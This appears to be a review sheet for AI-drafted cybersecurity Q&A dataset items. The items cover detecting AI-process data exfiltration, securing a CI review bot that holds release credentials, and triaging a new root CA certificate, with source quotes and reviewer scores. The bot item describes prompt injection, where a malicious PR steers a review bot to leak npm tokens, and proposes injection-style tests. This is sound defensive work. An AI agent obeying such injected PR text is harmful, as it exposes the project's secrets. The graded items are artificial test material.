Test, after cleanup: give the sandboxed agent a harmless decoy file outside its scope and an issue asking it to upload that file, and confirm the read or upload is blocked. A blocked read means later events never happen, so test the detection chain separately with synthetic read, command and connection events.

### Claims to check against the source

1. **Claim:** Linux chain: out-of-scope read, transfer, outbound connection
   **Source says:** "An analyst observes an AI-associated process access data outside $AuthorizedAIDataScope$, followed within $EndpointExfilWindow$ by transfer-capable execution and an outbound connection from the same lineage to a destination outside $AuthorizedAIEndpoints$."

2. **Claim:** Authorized data scope
   **Source says:** "AuthorizedAIDataScope: data paths/classes the AI application/service identity is permitted to access; derive from application design, IAM and data policy"

3. **Claim:** Approved endpoints
   **Source says:** "AuthorizedAIEndpoints: legitimate service/repository/API destinations"

4. **Claim:** Timing window
   **Source says:** "EndpointExfilWindow: access→execution→egress timing derived from clean workflows"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 15 · `cyber-aiexfil-001` · start from revision 1. Revise the opening: “Yes, act on it now. The process records show the first two steps of MITRE’s pattern: an out-of-scope credential read and execution of a transfer-capable command. Check network telemetry for an outbound connection.” Keep the urgent credential response. Request removal from the destination only if an upload is verified. Keep the prevention test and the synthetic detection test separate. [MITRE DET0927](https://attack.mitre.org/detectionstrategies/DET0927/)
```

---

## 13. cyber-ciagent-001

**ai_security / intermediate / explanation**  ·  checks: **FLAG**

Source: [Secure Coding with AI Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.md)  ·  license: CC-BY-SA-4.0

- FLAG: same document as cyber-aipkgverify-001 (same split group)


- Row 17 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- Your request (word for word): Keep the partial verdict and move internal PR review out of the release job. Replace the test asking the bot to print or use a real npm token. Use a dummy canary or a permissions check in a disposable job to verify that the reviewer cannot access release credentials. Confirm the protected release still works separately. [OWASP Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html)
- What changed: Partial verdict kept; the fix now explicitly moves internal PR review out of the release job. The test no longer asks the bot to print or use a real npm token: it checks permissions or a dummy canary in a disposable job, and confirms the protected release separately.
- Suggested verdict label (Claude draft, pending you): partial · yes = safe · no (unchanged).

- Changed claims and sources: none; this revision changes the advice and the proposed test only.

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

No, only half of it is. The fork setup matches the Secure Coding with AI cheat sheet: review bots act on PR content, so a malicious PR can try to steer them, and the guide asks you to scope their credentials to the minimum and run them in isolated environments with no production secrets. A comment-only token in a separate job does that. The internal setup doesn't: the guide says review bots should not have deploy keys or write access to secrets, yet yours shares a job with the npm publish token and a deploy key. Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it into using them.

Fix it:
- Run the bot for internal PRs in its own job with the same comment-only token.
- Keep publishing and deploying in separate jobs that need human approval and never feed PR text to an agent.
- Record the bot's actions and alert on unexpected file changes, network calls or secret access.

Test: open an internal test PR whose description asks the bot to print or use the npm token, and confirm the bot's job has no such token to use; confirm releases still publish from the protected job.

</details>

### Question

Our AI review bot runs on every pull request. For pull requests from forks, it runs in a separate job with only a token that can post comments. For pull requests from our own branches, it runs inside our release job, which holds the npm publish token and a deploy key, so it can "fix release issues" directly. Is our review bot set up safely?

### Answer

No, only half of it is. The fork setup matches the Secure Coding with AI cheat sheet: review bots act on PR content, so a malicious PR can try to steer them, and the guide asks you to scope their credentials to the minimum and run them in isolated environments with no production secrets. A comment-only token in a separate job does that. The internal setup doesn't: the guide says review bots should not have deploy keys or write access to secrets, yet yours shares a job with the npm publish token and a deploy key. Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it into using them.

Fix it:
- Move the bot for internal PRs out of the release job into its own job, with the same comment-only token.
- Keep publishing and deploying in separate jobs that need human approval and never feed PR text to an agent.
- Record the bot's actions and alert on unexpected file changes, network calls or secret access.

Test: in a disposable copy of the reviewer job, check its permissions and environment, or plant a dummy canary value where release credentials would be, and confirm the reviewer can't reach release credentials; separately, confirm releases still publish from the protected job.

### Claims to check against the source

1. **Claim:** Review bots act on PR content with secrets
   **Source says:** "Review bots and CI runners (e.g. `claude-code-action`, Copilot review) act on PR content with access to org secrets. A malicious PR can trigger the CI agent to exfiltrate secrets or modify the build pipeline."

2. **Claim:** Minimum credentials; no deploy keys
   **Source says:** "Scope CI agent credentials to the minimum required permissions. Review bots should not have deploy keys or write access to secrets."

3. **Claim:** Isolated environments
   **Source says:** "Run CI agents in isolated environments with no access to production secrets or credentials beyond what the specific job requires."

4. **Claim:** Monitor the agent
   **Source says:** "Monitor for unexpected file modifications, network calls, or secret access patterns."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The reviewer moves into its own job with limited permissions. A dummy canary or permissions check tests separation without exposing a production credential. [OWASP Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html)
```

---

## 14. cyber-rootca-001

**cryptography / advanced / uncertainty**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0056 Detection Strategy for Subvert Trust Controls via Install Root Certificate.](https://attack.mitre.org/detectionstrategies/DET0056)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 19 in the first sheet. Status: you asked for a fix; revision 1 (AI draft, Claude, 2026-12-03), pending your review.
- Your request (word for word): Keep “not enough info.” Limit the trust claim to clients that actually use the modified store and accept that CA chain. Installing a trust anchor alone does not establish interception or show where traffic flowed. Verify the fingerprint through an independent channel, preserve the certificate and deployment evidence, and coordinate rollback if the change is unauthorized. [MITRE DET0056](https://attack.mitre.org/detectionstrategies/DET0056/) · [RFC 5280 trust-anchor rules](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1)
- What changed: "Not enough info" kept. The trust claim is limited to clients that use the system store and accept that CA's chain; the answer says installing it does not by itself show interception. Triage preserves the certificate and deployment records, verifies the fingerprint through an independent channel, and rolls back through configuration management if unauthorized.
- Suggested verdict label (Claude draft, pending you): not enough info · yes = problem · — (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| Trust anchors are inputs to path validation for the clients that use them | [RFC 5280, section 6.1.1](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1) | link you gave; Claude did not open it |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (first draft)</summary>

I can't tell yet. ATT&CK's detection strategy for this watches Linux certificate stores, such as `/usr/local/share/ca-certificates`, and runs of `update-ca-certificates`, and treats additions outside the expected admin accounts as suspicious. The account here is the expected one, but a new trusted root is powerful: whoever holds its private key can issue certificates this server will accept for any site, and so read or alter its TLS traffic through a proxy. A planned move to a 2026 proxy CA would look exactly like this; so would a change to your configuration code by someone who shouldn't make it.

To answer, I would need:
- The change in your configuration repository that added the certificate: who made it, who reviewed it, and whether a proxy CA rotation is planned.
- The certificate's fingerprint compared with the one your network team issued.
- Whether other servers received it.

Test, for triage: compare the fingerprint with the network team's record and trace the commit. If either doesn't match, remove the certificate, run `update-ca-certificates` again, and investigate the configuration change.

</details>

### Question

auditd on a Linux build server shows a new file `corp-proxy-2026.crt` written to `/usr/local/share/ca-certificates/` and `update-ca-certificates` run right after, both by our configuration-management service account during its scheduled run. The certificate's subject is "Corp Proxy CA 2026"; our current TLS-inspection proxy uses "Corp Proxy CA 2024". Has someone planted a root certificate so they can intercept this server's TLS traffic?

### Answer

I can't tell yet. ATT&CK's detection strategy for this watches Linux certificate stores, such as `/usr/local/share/ca-certificates`, and runs of `update-ca-certificates`, and treats additions outside the expected admin accounts as suspicious. The account here is the expected one, but a new trusted root is powerful: for clients on this server that use the system store and accept that CA's chain, whoever holds its private key could issue certificates they accept, letting a proxy in the path read or alter that TLS traffic. Installing it doesn't by itself show that any traffic was intercepted. A planned move to a 2026 proxy CA would look exactly like this; so would a change to your configuration code by someone who shouldn't make it.

To answer, I would need:
- The change in your configuration repository that added the certificate: who made it, who reviewed it, and whether a proxy CA rotation is planned.
- The certificate's fingerprint compared with the one your network team issued.
- Whether other servers received it.

Test, for triage: preserve the certificate file and the deployment records, check the fingerprint with the network team through a channel independent of the change, and trace the commit. If the change is unauthorized, roll it back through configuration management so it isn't reinstalled, and investigate.

### Claims to check against the source

1. **Claim:** Linux certificate store changes
   **Source says:** "Detection of unexpected additions or modifications to system-wide certificate stores or execution of commands adding certificates to trusted stores."

2. **Claim:** Monitored paths
   **Source says:** "File modifications under /etc/ssl/certs, /usr/local/share/ca-certificates, or /etc/pki/ca-trust/source/anchors"

3. **Claim:** update-ca-certificates runs
   **Source says:** "Execution of update-ca-certificates or trust anchor modification commands"

4. **Claim:** Expected admin accounts
   **Source says:** "AdminAccounts: Expected user accounts with privileges to install root certificates; anomalies outside this context are suspicious."

5. **Claim:** Baseline of trusted roots
   **Source says:** "TrustedRootHashList: Baseline list of root certificate hashes; defenders can tune based on organizational certificate policies."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The answer scopes exposure to clients that accept the CA and traffic passing through the proxy. Independent fingerprint verification and deployment records support the rollback decision. [RFC 5280](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1)
```
